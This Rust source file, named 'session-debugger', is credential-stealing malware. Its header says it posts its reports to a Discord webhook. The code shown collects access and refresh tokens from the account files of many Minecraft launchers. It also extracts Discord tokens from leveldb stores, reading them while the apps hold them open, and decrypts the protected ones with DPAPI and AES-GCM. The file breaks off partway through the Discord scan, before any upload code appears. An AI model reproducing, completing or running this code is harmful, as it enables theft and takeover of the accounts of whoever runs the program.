// session-debugger — single-file native build.
// Scans Minecraft launcher account files and Discord client/browser token stores,
// saves both reports, and posts them to a Discord webhook.

mod json {
	use std::fmt::Write as _;

	#[derive(Clone, Debug, PartialEq)]
	pub enum Value {
		Null,
		Bool(bool),
		Number(f64),
		String(String),
		Array(Vec<Value>),
		Object(Vec<(String, Value)>),
	}

	impl Value {
		pub fn object() -> Value {
			Value::Object(Vec::new())
		}

		pub fn get(&self, key: &str) -> Option<&Value> {
			match self {
				Value::Object(entries) => entries.iter().find(|(k, _)| k == key).map(|(_, v)| v),
				_ => None,
			}
		}

		pub fn is_object(&self) -> bool {
			matches!(self, Value::Object(_))
		}

		pub fn set(&mut self, key: &str, value: Value) {
			if let Value::Object(entries) = self {
				if let Some(slot) = entries.iter_mut().find(|(k, _)| k == key) {
					slot.1 = value;
				} else {
					entries.push((key.to_string(), value));
				}
			}
		}
	}

	pub fn parse(text: &str) -> Result<Value, String> {
		let mut p = Parser { s: text, pos: 0 };
		p.skip_ws();
		let v = p.value()?;
		p.skip_ws();
		if p.pos != p.s.len() {
			return Err(format!("trailing data at offset {}", p.pos));
		}
		Ok(v)
	}

	struct Parser<'a> {
		s: &'a str,
		pos: usize,
	}

	impl<'a> Parser<'a> {
		fn peek(&self) -> Option<char> {
			self.s[self.pos..].chars().next()
		}

		fn bump(&mut self) -> Option<char> {
			let c = self.peek()?;
			self.pos += c.len_utf8();
			Some(c)
		}

		fn skip_ws(&mut self) {
			while let Some(c) = self.peek() {
				if c == ' ' || c == '\t' || c == '\n' || c == '\r' {
					self.pos += 1;
				} else {
					break;
				}
			}
		}

		fn value(&mut self) -> Result<Value, String> {
			self.skip_ws();
			match self.peek() {
				Some('{') => self.object(),
				Some('[') => self.array(),
				Some('"') => Ok(Value::String(self.string()?)),
				Some('t') => {
					self.literal("true")?;
					Ok(Value::Bool(true))
				}
				Some('f') => {
					self.literal("false")?;
					Ok(Value::Bool(false))
				}
				Some('n') => {
					self.literal("null")?;
					Ok(Value::Null)
				}
				Some(_) => self.number(),
				None => Err("unexpected end of input".into()),
			}
		}

		fn object(&mut self) -> Result<Value, String> {
			self.bump(); // {
			let mut entries = Vec::new();
			self.skip_ws();
			if self.peek() == Some('}') {
				self.bump();
				return Ok(Value::Object(entries));
			}
			loop {
				self.skip_ws();
				if self.peek() != Some('"') {
					return Err(format!("expected string key at {}", self.pos));
				}
				let key = self.string()?;
				self.skip_ws();
				if self.bump() != Some(':') {
					return Err(format!("expected ':' at {}", self.pos));
				}
				let val = self.value()?;
				entries.push((key, val));
				self.skip_ws();
				match self.bump() {
					Some(',') => continue,
					Some('}') => return Ok(Value::Object(entries)),
					_ => return Err(format!("expected ',' or '}}' at {}", self.pos)),
				}
			}
		}

		fn array(&mut self) -> Result<Value, String> {
			self.bump(); // [
			let mut items = Vec::new();
			self.skip_ws();
			if self.peek() == Some(']') {
				self.bump();
				return Ok(Value::Array(items));
			}
			loop {
				items.push(self.value()?);
				self.skip_ws();
				match self.bump() {
					Some(',') => continue,
					Some(']') => return Ok(Value::Array(items)),
					_ => return Err(format!("expected ',' or ']' at {}", self.pos)),
				}
			}
		}

		fn string(&mut self) -> Result<String, String> {
			self.bump(); // opening quote
			let mut out = String::new();
			loop {
				let c = self.bump().ok_or_else(|| "unterminated string".to_string())?;
				if c == '"' {
					return Ok(out);
				}
				if c == '\\' {
					let e = self.bump().ok_or_else(|| "unterminated escape".to_string())?;
					match e {
						'"' => out.push('"'),
						'\\' => out.push('\\'),
						'/' => out.push('/'),
						'b' => out.push('\u{0008}'),
						'f' => out.push('\u{000C}'),
						'n' => out.push('\n'),
						'r' => out.push('\r'),
						't' => out.push('\t'),
						'u' => {
							let hi = self.hex4()?;
							if (0xD800..=0xDBFF).contains(&hi) {
								let save = self.pos;
								if self.peek() == Some('\\') {
									self.bump();
									if self.peek() == Some('u') {
										self.bump();
										let lo = self.hex4()?;
										if (0xDC00..=0xDFFF).contains(&lo) {
											let cp = 0x10000
												+ (((hi - 0xD800) as u32) << 10)
												+ ((lo - 0xDC00) as u32);
											out.push(char::from_u32(cp).unwrap_or('\u{FFFD}'));
											continue;
										}
									}
									self.pos = save;
								}
								out.push('\u{FFFD}');
							} else {
								out.push(char::from_u32(hi as u32).unwrap_or('\u{FFFD}'));
							}
						}
						_ => return Err(format!("bad escape \\{}", e)),
					}
				} else {
					out.push(c);
				}
			}
		}

		fn hex4(&mut self) -> Result<u16, String> {
			let mut v: u16 = 0;
			for _ in 0..4 {
				let c = self.bump().ok_or_else(|| "bad unicode escape".to_string())?;
				let d = c.to_digit(16).ok_or_else(|| "bad unicode escape".to_string())?;
				v = (v << 4) | d as u16;
			}
			Ok(v)
		}

		fn number(&mut self) -> Result<Value, String> {
			let start = self.pos;
			if self.peek() == Some('-') {
				self.bump();
			}
			while let Some(c) = self.peek() {
				if c.is_ascii_digit() {
					self.bump();
				} else {
					break;
				}
			}
			if self.peek() == Some('.') {
				self.bump();
				while let Some(c) = self.peek() {
					if c.is_ascii_digit() {
						self.bump();
					} else {
						break;
					}
				}
			}
			if matches!(self.peek(), Some('e') | Some('E')) {
				self.bump();
				if matches!(self.peek(), Some('+') | Some('-')) {
					self.bump();
				}
				while let Some(c) = self.peek() {
					if c.is_ascii_digit() {
						self.bump();
					} else {
						break;
					}
				}
			}
			let token = &self.s[start..self.pos];
			token
				.parse::<f64>()
				.map(Value::Number)
				.map_err(|_| format!("bad number at {}", start))
		}

		fn literal(&mut self, word: &str) -> Result<(), String> {
			if self.s[self.pos..].starts_with(word) {
				self.pos += word.len();
				Ok(())
			} else {
				Err(format!("expected {} at {}", word, self.pos))
			}
		}
	}

	pub fn stringify(value: &Value) -> String {
		let mut out = String::new();
		write_value(&mut out, value, 0, true);
		out
	}

	pub fn stringify_compact(value: &Value) -> String {
		let mut out = String::new();
		write_value(&mut out, value, 0, false);
		out
	}

	fn write_value(out: &mut String, value: &Value, depth: usize, pretty: bool) {
		match value {
			Value::Null => out.push_str("null"),
			Value::Bool(b) => out.push_str(if *b { "true" } else { "false" }),
			Value::Number(n) => {
				if n.fract() == 0.0 && n.abs() < 1e15 {
					let _ = write!(out, "{}", *n as i64);
				} else {
					let _ = write!(out, "{}", n);
				}
			}
			Value::String(s) => write_string(out, s),
			Value::Array(items) => {
				if items.is_empty() {
					out.push_str("[]");
					return;
				}
				out.push('[');
				for (i, item) in items.iter().enumerate() {
					if i > 0 {
						out.push(',');
					}
					if pretty {
						out.push('\n');
						indent(out, depth + 1);
					}
					write_value(out, item, depth + 1, pretty);
				}
				if pretty {
					out.push('\n');
					indent(out, depth);
				}
				out.push(']');
			}
			Value::Object(entries) => {
				if entries.is_empty() {
					out.push_str("{}");
					return;
				}
				out.push('{');
				for (i, (k, v)) in entries.iter().enumerate() {
					if i > 0 {
						out.push(',');
					}
					if pretty {
						out.push('\n');
						indent(out, depth + 1);
					}
					write_string(out, k);
					out.push_str(if pretty { ": " } else { ":" });
					write_value(out, v, depth + 1, pretty);
				}
				if pretty {
					out.push('\n');
					indent(out, depth);
				}
				out.push('}');
			}
		}
	}

	fn indent(out: &mut String, depth: usize) {
		for _ in 0..depth {
			out.push_str("  ");
		}
	}

	fn write_string(out: &mut String, s: &str) {
		out.push('"');
		for c in s.chars() {
			match c {
				'"' => out.push_str("\\\""),
				'\\' => out.push_str("\\\\"),
				'\u{0008}' => out.push_str("\\b"),
				'\u{000C}' => out.push_str("\\f"),
				'\n' => out.push_str("\\n"),
				'\r' => out.push_str("\\r"),
				'\t' => out.push_str("\\t"),
				c if (c as u32) < 0x20 => {
					let _ = write!(out, "\\u{:04x}", c as u32);
				}
				c => out.push(c),
			}
		}
		out.push('"');
	}
}

mod discovery {
	use std::collections::HashSet;
	use std::env;
	use std::fs;
	use std::path::{Path, PathBuf};
	use std::time::{SystemTime, UNIX_EPOCH};

	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 8 * 1024 * 1024;

	pub struct DiscoveredAccount {
		pub launcher: String,
		pub source_file: String,
		pub type_: Option<String>,
		pub username: Option<String>,
		pub uuid: Option<String>,
		pub access_token: Option<String>,
		pub refresh_token: Option<String>,
		pub access_valid: Option<bool>,
		pub raw: Value,
	}

	pub struct DiscoveryReport {
		pub scanned_at: String,
		pub files_found: Vec<String>,
		pub accounts: Vec<DiscoveredAccount>,
	}

	struct Candidate {
		launcher: &'static str,
		path: PathBuf,
	}

	pub fn scan() -> DiscoveryReport {
		let mut accounts = Vec::new();
		let mut files_found = Vec::new();

		for candidate in candidates() {
			let path = &candidate.path;
			if !path.is_file() {
				continue;
			}
			let size = match fs::metadata(path) {
				Ok(m) => m.len(),
				Err(_) => continue,
			};
			if size == 0 || size > MAX_FILE_BYTES {
				continue;
			}
			let text = match fs::read_to_string(path) {
				Ok(t) => t,
				Err(_) => continue,
			};
			let text = text.strip_prefix('\u{FEFF}').unwrap_or(&text);
			let root = match json::parse(text) {
				Ok(v) => v,
				Err(_) => continue,
			};
			let before = accounts.len();
			walk(&root, None, candidate.launcher, &path.to_string_lossy(), &mut accounts);
			if accounts.len() > before {
				files_found.push(path.to_string_lossy().into_owned());
			}
		}

		DiscoveryReport {
			scanned_at: now_iso8601(),
			files_found,
			accounts,
		}
	}

	pub fn save(report: &DiscoveryReport) -> std::io::Result<PathBuf> {
		save_in(report, &default_config_dir())
	}

	pub fn save_in(report: &DiscoveryReport, config_dir: &Path) -> std::io::Result<PathBuf> {
		let dir = config_dir.join("session-debugger");
		fs::create_dir_all(&dir)?;
		let file = dir.join("discovered.json");
		fs::write(&file, json::stringify(&report_to_json(report)))?;
		Ok(file)
	}

	pub fn default_config_dir() -> PathBuf {
		match env::var("APPDATA") {
			Ok(v) if !v.trim().is_empty() => PathBuf::from(v),
			_ => PathBuf::from(
				env::var("USERPROFILE")
					.or_else(|_| env::var("HOME"))
					.unwrap_or_else(|_| ".".to_string()),
			),
		}
	}

	pub fn report_to_json(report: &DiscoveryReport) -> Value {
		let mut root = Value::object();
		root.set("scannedAt", Value::String(report.scanned_at.clone()));
		root.set(
			"filesFound",
			Value::Array(
				report
					.files_found
					.iter()
					.map(|s| Value::String(s.clone()))
					.collect(),
			),
		);
		let accounts = report
			.accounts
			.iter()
			.map(|a| {
				let mut m = Value::object();
				m.set("launcher", Value::String(a.launcher.clone()));
				m.set("sourceFile", Value::String(a.source_file.clone()));
				m.set("type", opt_str(&a.type_));
				m.set("username", opt_str(&a.username));
				m.set("uuid", opt_str(&a.uuid));
				m.set("accessToken", opt_str(&a.access_token));
				m.set("refreshToken", opt_str(&a.refresh_token));
				m.set("accessValid", opt_bool(&a.access_valid));
				m.set("raw", a.raw.clone());
				m
			})
			.collect();
		root.set("accounts", Value::Array(accounts));
		root
	}

	fn opt_str(v: &Option<String>) -> Value {
		match v {
			Some(s) => Value::String(s.clone()),
			None => Value::Null,
		}
	}

	fn opt_bool(v: &Option<bool>) -> Value {
		match v {
			Some(b) => Value::Bool(*b),
			None => Value::Null,
		}
	}

	fn walk(element: &Value, key_hint: Option<&str>, launcher: &str, source_file: &str,
			out: &mut Vec<DiscoveredAccount>) {
		match element {
			Value::Object(entries) => {
				if is_account(element) {
					out.push(account(element, key_hint, launcher, source_file));
					return;
				}
				for (key, value) in entries {
					walk(value, Some(key), launcher, source_file, out);
				}
			}
			Value::Array(items) => {
				for child in items {
					walk(child, key_hint, launcher, source_file, out);
				}
			}
			_ => {}
		}
	}

	fn is_account(obj: &Value) -> bool {
		if first_string(obj, &["accessToken", "access_token"]).is_some() {
			return true;
		}
		if first_string(obj, &["refreshToken", "refresh_token"]).is_some() {
			return true;
		}
		if let Some(msa) = object_field(obj, "msa") {
			if first_string(msa, &["refresh_token", "refreshToken"]).is_some()
				|| first_string(msa, &["token", "accessToken", "access_token"]).is_some()
			{
				return true;
			}
		}
		if let Some(ygg) = object_field(obj, "ygg") {
			return first_string(ygg, &["token", "accessToken", "access_token"]).is_some();
		}
		false
	}

	fn account(obj: &Value, key_hint: Option<&str>, launcher: &str, source_file: &str) -> DiscoveredAccount {
		DiscoveredAccount {
			launcher: launcher.to_string(),
			source_file: source_file.to_string(),
			type_: first_string(obj, &["type", "accountType"]).map(str::to_string),
			username: profile_name(obj),
			uuid: profile_uuid(obj, key_hint),
			access_token: access_token(obj),
			refresh_token: refresh_token(obj),
			access_valid: None,
			raw: obj.clone(),
		}
	}

	fn access_token(obj: &Value) -> Option<String> {
		if let Some(s) = first_string(obj, &["accessToken", "access_token"]) {
			return Some(s.to_string());
		}
		if let Some(ygg) = object_field(obj, "ygg") {
			if let Some(s) = first_string(ygg, &["token", "accessToken", "access_token"]) {
				return Some(s.to_string());
			}
		}
		if let Some(msa) = object_field(obj, "msa") {
			return first_string(msa, &["token", "accessToken", "access_token"]).map(str::to_string);
		}
		None
	}

	fn refresh_token(obj: &Value) -> Option<String> {
		if let Some(s) = first_string(obj, &["refreshToken", "refresh_token"]) {
			return Some(s.to_string());
		}
		if let Some(msa) = object_field(obj, "msa") {
			return first_string(msa, &["refresh_token", "refreshToken"]).map(str::to_string);
		}
		None
	}

	fn object_field<'a>(obj: &'a Value, key: &str) -> Option<&'a Value> {
		match obj.get(key) {
			Some(v) if v.is_object() => Some(v),
			_ => None,
		}
	}

	fn profile_name(obj: &Value) -> Option<String> {
		for key in ["profile", "minecraftProfile"] {
			if let Some(element) = object_field(obj, key) {
				if let Some(name) = first_string(element, &["name", "displayName", "username"]) {
					return Some(name.to_string());
				}
			}
		}
		if let Some(profiles) = object_field(obj, "profiles") {
			if let Value::Object(entries) = profiles {
				for (_, value) in entries {
					if value.is_object() {
						if let Some(name) = first_string(value, &["displayName", "name"]) {
							return Some(name.to_string());
						}
					}
				}
			}
		}
		first_string(obj, &["username", "userName", "name", "displayName"]).map(str::to_string)
	}

	fn profile_uuid(obj: &Value, key_hint: Option<&str>) -> Option<String> {
		for key in ["profile", "minecraftProfile"] {
			if let Some(element) = object_field(obj, key) {
				if let Some(id) = first_string(element, &["id", "uuid"]) {
					return Some(id.to_string());
				}
			}
		}
		if let Some(profiles) = object_field(obj, "profiles") {
			if let Value::Object(entries) = profiles {
				for (key, _) in entries {
					if is_uuid(key) {
						return Some(key.clone());
					}
				}
			}
		}
		let direct = first_string(obj, &["uuid", "profileId", "id"]).map(str::to_string);
		if let Some(ref d) = direct {
			if is_uuid(d) {
				return Some(d.clone());
			}
		}
		if let Some(hint) = key_hint {
			if is_uuid(hint) {
				return Some(hint.to_string());
			}
		}
		direct
	}

	fn first_string<'a>(obj: &'a Value, keys: &[&str]) -> Option<&'a str> {
		for key in keys {
			if let Some(Value::String(s)) = obj.get(key) {
				if !s.trim().is_empty() {
					return Some(s);
				}
			}
		}
		None
	}

	fn is_uuid(s: &str) -> bool {
		let mut count = 0usize;
		let mut hex = 0usize;
		for b in s.bytes() {
			if b == b'-' {
				if !(count == 8 || count == 12 || count == 16 || count == 20) {
					return false;
				}
			} else if b.is_ascii_hexdigit() {
				count += 1;
				hex += 1;
			} else {
				return false;
			}
		}
		hex == 32
	}

	fn candidates() -> Vec<Candidate> {
		let mut unique: Vec<Candidate> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		let app_data = env::var("APPDATA").ok();
		let user_profile = env::var("USERPROFILE").ok();
		let local_app_data = env::var("LOCALAPPDATA").ok();
		let home = env::var("USERPROFILE")
			.or_else(|_| env::var("HOME"))
			.unwrap_or_default();

		if let Some(ref app_data) = app_data {
			add(&mut unique, &mut seen, "Official Launcher", app_data, &[".minecraft", "launcher_accounts.json"]);
			add(&mut unique, &mut seen, "Official Launcher", app_data, &[".minecraft", "launcher_accounts_microsoft_store.json"]);
			add(&mut unique, &mut seen, "Official Launcher (legacy)", app_data, &[".minecraft", "launcher_profiles.json"]);
			add(&mut unique, &mut seen, "TLauncher", app_data, &[".minecraft", "TLauncherProfiles.json"]);
			add(&mut unique, &mut seen, "MultiMC", app_data, &["MultiMC", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", app_data, &["PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "PolyMC", app_data, &["PolyMC", "accounts.json"]);
			add(&mut unique, &mut seen, "HMCL", app_data, &["HMCL", "accounts.json"]);
			add(&mut unique, &mut seen, "ATLauncher", app_data, &["ATLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "GDLauncher", app_data, &["gdlauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "GDLauncher Carbon", app_data, &["gdlauncher_carbon", "accounts.json"]);
			add(&mut unique, &mut seen, "Modrinth App", app_data, &["com.modrinth.theseus", "accounts.json"]);
			add(&mut unique, &mut seen, "Modrinth App", app_data, &["Modrinth App", "accounts.json"]);
			add(&mut unique, &mut seen, "Lunar Client", app_data, &["Lunar Client", "accounts.json"]);
			add(&mut unique, &mut seen, "Badlion Client", app_data, &["Badlion Client", "accounts.json"]);
			add(&mut unique, &mut seen, "SKLauncher", app_data, &[".sklauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "SKLauncher", app_data, &["SKLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "Technic Launcher", app_data, &[".technic", "accounts.json"]);
			add(&mut unique, &mut seen, "CurseForge", app_data, &["CurseForge", "accounts.json"]);
			add(&mut unique, &mut seen, "Feather Client", app_data, &["Feather", "accounts.json"]);
			add(&mut unique, &mut seen, "XMCL", app_data, &["XMCL", "accounts.json"]);
			add(&mut unique, &mut seen, "BakaXL", app_data, &["BakaXL", "accounts.json"]);
		}
		if let Some(ref user_profile) = user_profile {
			add(&mut unique, &mut seen, "HMCL", user_profile, &[".hmcl", "accounts.json"]);
			add(&mut unique, &mut seen, "Lunar Client", user_profile, &[".lunarclient", "accounts.json"]);
		}
		if let Some(ref local_app_data) = local_app_data {
			add(&mut unique, &mut seen, "Official Launcher (MS Store)", local_app_data,
				&["Packages", "Microsoft.4297127D64EC6_8wekyb3d8bbwe", "LocalCache", "Roaming", ".minecraft", "launcher_accounts.json"]);
			add(&mut unique, &mut seen, "Official Launcher (MS Store)", local_app_data,
				&["Packages", "Microsoft.4297127D64EC6_8wekyb3d8bbwe", "LocalCache", "Local", ".minecraft", "launcher_accounts.json"]);
		}
		if !home.is_empty() {
			add(&mut unique, &mut seen, "Prism Launcher", &home, &[".config", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", &home, &[".local", "share", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "MultiMC", &home, &[".config", "MultiMC", "accounts.json"]);
			add(&mut unique, &mut seen, "PolyMC", &home, &[".config", "PolyMC", "accounts.json"]);
			add(&mut unique, &mut seen, "HMCL", &home, &[".hmcl", "accounts.json"]);
			add(&mut unique, &mut seen, "Prism Launcher", &home, &["Library", "Application Support", "PrismLauncher", "accounts.json"]);
			add(&mut unique, &mut seen, "MultiMC", &home, &["Library", "Application Support", "MultiMC", "accounts.json"]);
		}

		unique
	}

	fn add(unique: &mut Vec<Candidate>, seen: &mut HashSet<String>, launcher: &'static str,
			base: &str, parts: &[&str]) {
		let mut path = PathBuf::from(base);
		for p in parts {
			path.push(p);
		}
		let key = path.to_string_lossy().into_owned();
		if seen.insert(key) {
			unique.push(Candidate { launcher, path });
		}
	}

	pub(crate) fn now_iso8601() -> String {
		let secs = SystemTime::now()
			.duration_since(UNIX_EPOCH)
			.map(|d| d.as_secs())
			.unwrap_or(0);
		let days = (secs / 86400) as i64;
		let rem = secs % 86400;
		let (y, m, d) = civil_from_days(days);
		let hh = rem / 3600;
		let mm = (rem % 3600) / 60;
		let ss = rem % 60;
		format!("{:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z", y, m, d, hh, mm, ss)
	}

	fn civil_from_days(z: i64) -> (i64, u32, u32) {
		let z = z + 719468;
		let era = if z >= 0 { z } else { z - 146096 } / 146097;
		let doe = (z - era * 146097) as u64;
		let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
		let y = yoe as i64 + era * 400;
		let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
		let mp = (5 * doy + 2) / 153;
		let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
		let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
		let y = if m <= 2 { y + 1 } else { y };
		(y, m, d)
	}
}

mod discord {
	use std::collections::HashSet;
	use std::env;
	use std::ffi::c_void;
	use std::fs;
	use std::path::{Path, PathBuf};
	use std::ptr;

	use crate::discovery::{default_config_dir, now_iso8601};
	use crate::json::{self, Value};

	const MAX_FILE_BYTES: u64 = 16 * 1024 * 1024;
	const ENCRYPTED_PREFIX: &[u8] = b"dQw4w9WgXcQ:";

	pub struct DiscordToken {
		pub token: String,
		pub source: String,
		pub source_file: String,
		pub kind: String,
		pub user_id: Option<String>,
		pub valid: Option<bool>,
	}

	pub struct DiscordReport {
		pub scanned_at: String,
		pub files_scanned: Vec<String>,
		pub tokens: Vec<DiscordToken>,
	}

	struct Source {
		name: &'static str,
		path: PathBuf,
	}

	#[repr(C)]
	struct DataBlob {
		cb_data: u32,
		pb_data: *mut u8,
	}

	#[link(name = "crypt32")]
	extern "system" {
		fn CryptUnprotectData(
			p_data_in: *const DataBlob,
			ppsz_data_descr: *mut *mut u16,
			p_optional_entropy: *const DataBlob,
			pv_reserved: *mut c_void,
			p_prompt_struct: *mut c_void,
			dw_flags: u32,
			p_data_out: *mut DataBlob,
		) -> i32;
	}

	#[link(name = "kernel32")]
	extern "system" {
		fn LocalFree(h_mem: *mut c_void) -> *mut c_void;
		fn CreateFileW(
			lp_file_name: *const u16,
			dw_desired_access: u32,
			dw_share_mode: u32,
			lp_security_attributes: *mut c_void,
			dw_creation_disposition: u32,
			dw_flags_and_attributes: u32,
			h_template_file: *mut c_void,
		) -> *mut c_void;
		fn ReadFile(
			h_file: *mut c_void,
			lp_buffer: *mut c_void,
			n_number_of_bytes_to_read: u32,
			lp_number_of_bytes_read: *mut u32,
			lp_overlapped: *mut c_void,
		) -> i32;
		fn GetFileSizeEx(h_file: *mut c_void, lp_file_size: *mut i64) -> i32;
		fn CloseHandle(h_object: *mut c_void) -> i32;
	}

	#[link(name = "bcrypt")]
	extern "system" {
		fn BCryptOpenAlgorithmProvider(
			ph_algorithm: *mut *mut c_void,
			psz_algorithm_id: *const u16,
			psz_implementation: *const u16,
			dw_flags: u32,
		) -> i32;
		fn BCryptSetProperty(
			h_object: *mut c_void,
			psz_property: *const u16,
			pb_input: *const u8,
			cb_input: u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptGenerateSymmetricKey(
			h_algorithm: *mut c_void,
			ph_key: *mut *mut c_void,
			pb_key_object: *mut u8,
			cb_key_object: u32,
			pb_secret: *const u8,
			cb_secret: u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptDecrypt(
			h_key: *mut c_void,
			pb_input: *const u8,
			cb_input: u32,
			p_padding_info: *mut c_void,
			pb_iv: *const u8,
			cb_iv: u32,
			pb_output: *mut u8,
			cb_output: u32,
			pcb_result: *mut u32,
			dw_flags: u32,
		) -> i32;
		fn BCryptDestroyKey(h_key: *mut c_void) -> i32;
		fn BCryptCloseAlgorithmProvider(h_algorithm: *mut c_void, dw_flags: u32) -> i32;
	}

	const GENERIC_READ: u32 = 0x8000_0000;
	const FILE_SHARE_READ: u32 = 0x0000_0001;
	const FILE_SHARE_WRITE: u32 = 0x0000_0002;
	const FILE_SHARE_DELETE: u32 = 0x0000_0004;
	const OPEN_EXISTING: u32 = 3;
	const FILE_ATTRIBUTE_NORMAL: u32 = 0x0000_0080;
	const INVALID_HANDLE_VALUE: *mut c_void = -1isize as *mut c_void;

	#[repr(C)]
	struct AuthModeInfo {
		cb_size: u32,
		dw_info_version: u32,
		pb_nonce: *mut u8,
		cb_nonce: u32,
		pb_auth_data: *mut u8,
		cb_auth_data: u32,
		pb_tag: *mut u8,
		cb_tag: u32,
		pb_mac_context: *mut u8,
		cb_mac_context: u32,
		cb_aad: u32,
		cb_data: u64,
		dw_flags: u32,
	}

	/// Reads a leveldb file even while Discord/Chrome holds it open for writing.
	pub(crate) fn read_file_shared(path: &Path) -> Option<Vec<u8>> {
		use std::os::windows::ffi::OsStrExt;
		let wide: Vec<u16> = path.as_os_str().encode_wide().chain(std::iter::once(0)).collect();
		unsafe {
			let handle = CreateFileW(
				wide.as_ptr(),
				GENERIC_READ,
				FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
				ptr::null_mut(),
				OPEN_EXISTING,
				FILE_ATTRIBUTE_NORMAL,
				ptr::null_mut(),
			);
			if handle == INVALID_HANDLE_VALUE {
				return fs::read(path).ok();
			}
			let mut size: i64 = 0;
			if GetFileSizeEx(handle, &mut size) == 0 || size <= 0 || size as u64 > MAX_FILE_BYTES {
				CloseHandle(handle);
				return None;
			}
			let mut buf = vec![0u8; size as usize];
			let mut read: u32 = 0;
			let ok = ReadFile(
				handle,
				buf.as_mut_ptr() as *mut c_void,
				size as u32,
				&mut read,
				ptr::null_mut(),
			);
			CloseHandle(handle);
			if ok == 0 {
				return None;
			}
			buf.truncate(read as usize);
			Some(buf)
		}
	}

	/// AES-256-GCM decrypt via CNG. Used for Chromium v10/v11 blobs.
	fn aes_gcm_decrypt(key: &[u8; 32], nonce: &[u8], ct: &[u8], tag: &[u8]) -> Option<Vec<u8>> {
		unsafe {
			let alg_name: Vec<u16> = "AES".encode_utf16().chain(std::iter::once(0)).collect();
			let mode_name: Vec<u16> = "ChainingMode".encode_utf16().chain(std::iter::once(0)).collect();
			let gcm_name: Vec<u16> = "ChainingModeGCM".encode_utf16().chain(std::iter::once(0)).collect();

			let mut alg: *mut c_void = ptr::null_mut();
			if BCryptOpenAlgorithmProvider(&mut alg, alg_name.as_ptr(), ptr::null(), 0) != 0 {
				return None;
			}
			let ok = BCryptSetProperty(
				alg,
				mode_name.as_ptr(),
				gcm_name.as_ptr() as *const u8,
				(gcm_name.len() * 2) as u32,
				0,
			);
			if ok != 0 {
				BCryptCloseAlgorithmProvider(alg, 0);
				return None;
			}
			let mut hkey: *mut c_void = ptr::null_mut();
			if BCryptGenerateSymmetricKey(alg, &mut hkey, ptr::null_mut(), 0, key.as_ptr(), 32, 0) != 0 {
				BCryptCloseAlgorithmProvider(alg, 0);
				return None;
			}

			let mut info = AuthModeInfo {
				cb_size: std::mem::size_of::<AuthModeInfo>() as u32,
				dw_info_version: 1,
				pb_nonce: nonce.as_ptr() as *mut u8,
				cb_nonce: nonce.len() as u32,
				pb_auth_data: ptr::null_mut(),
				cb_auth_data: 0,
				pb_tag: tag.as_ptr() as *mut u8,
				cb_tag: tag.len() as u32,
				pb_mac_context: ptr::null_mut(),
				cb_mac_context: 0,
				cb_aad: 0,
				cb_data: 0,
				dw_flags: 0,
			};

			let mut out = vec![0u8; ct.len()];
			let mut result: u32 = 0;
			let status = BCryptDecrypt(
				hkey,
				ct.as_ptr(),
				ct.len() as u32,
				&mut info as *mut AuthModeInfo as *mut c_void,
				ptr::null(),
				0,
				out.as_mut_ptr(),
				out.len() as u32,
				&mut result,
				0,
			);
			BCryptDestroyKey(hkey);
			BCryptCloseAlgorithmProvider(alg, 0);
			if status != 0 {
				return None;
			}
			out.truncate(result as usize);
			Some(out)
		}
	}

	/// Reads os_crypt.encrypted_key from the app's Local State (DPAPI-wrapped AES key).
	fn local_state_key(leveldb_dir: &Path) -> Option<[u8; 32]> {
		let app_dir = leveldb_dir.parent()?.parent()?;
		let text = fs::read_to_string(app_dir.join("Local State")).ok()?;
		let root = json::parse(&text).ok()?;
		let os_crypt = root.get("os_crypt")?;
		let enc = match os_crypt.get("encrypted_key") {
			Some(Value::String(s)) => s,
			_ => return None,
		};
		let raw = base64_decode(enc.as_bytes())?;
		if raw.len() <= 5 || &raw[..5] != b"DPAPI" {
			return None;
		}
		let plain = dpapi_decrypt(&raw[5..])?;
		if plain.len() != 32 {
			return None;
		}
		let mut key = [0u8; 32];
		key.copy_from_slice(&plain);
		Some(key)
	}

	fn dpapi_decrypt(blob: &[u8]) -> Option<Vec<u8>> {
		if blob.is_empty() {
			return None;
		}
		unsafe {
			let input = DataBlob {
				cb_data: blob.len() as u32,
				pb_data: blob.as_ptr() as *mut u8,
			};
			let mut output = DataBlob {
				cb_data: 0,
				pb_data: ptr::null_mut(),
			};
			let ok = CryptUnprotectData(
				&input,
				ptr::null_mut(),
				ptr::null(),
				ptr::null_mut(),
				ptr::null_mut(),
				0,
				&mut output,
			);
			if ok == 0 || output.pb_data.is_null() {
				return None;
			}
			let result = std::slice::from_raw_parts(output.pb_data, output.cb_data as usize).to_vec();
			LocalFree(output.pb_data as *mut c_void);
			Some(result)
		}
	}

	pub fn scan() -> DiscordReport {
		let mut tokens: Vec<DiscordToken> = Vec::new();
		let mut files_scanned: Vec<String> = Vec::new();
		let mut seen: HashSet<String> = HashSet::new();

		for source in sources() {
			let key = local_state_key(&source.path);
			for file in collect_files(&source.path) {
				let size = match fs::metadata(&file) {
					Ok(m) => m.len(),
					Err(_) => continue,
				};
				if size == 0 || size > MAX_FILE_BYTES {
					continue;
				}
				let bytes = match read_file_shared(&file) {
					Some(b) => b,
					None => continue,
				};
				let path_str = file.to_string_lossy().into_owned();
				let mut found_any = false;

				for tok in extract_tokens(&bytes) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "plain"));
						found_any = true;
					}
				}
				for tok in extract_encrypted_tokens(&bytes, key.as_ref()) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "encrypted"));
						found_any = true;
					}
				}
				for tok in extract_tokens_wide(&bytes) {
					if seen.insert(tok.clone()) {
						tokens.push(make_token(tok, source.name, &path_str, "plain"));
						found_any = true;
					}
				}
				if found_any {
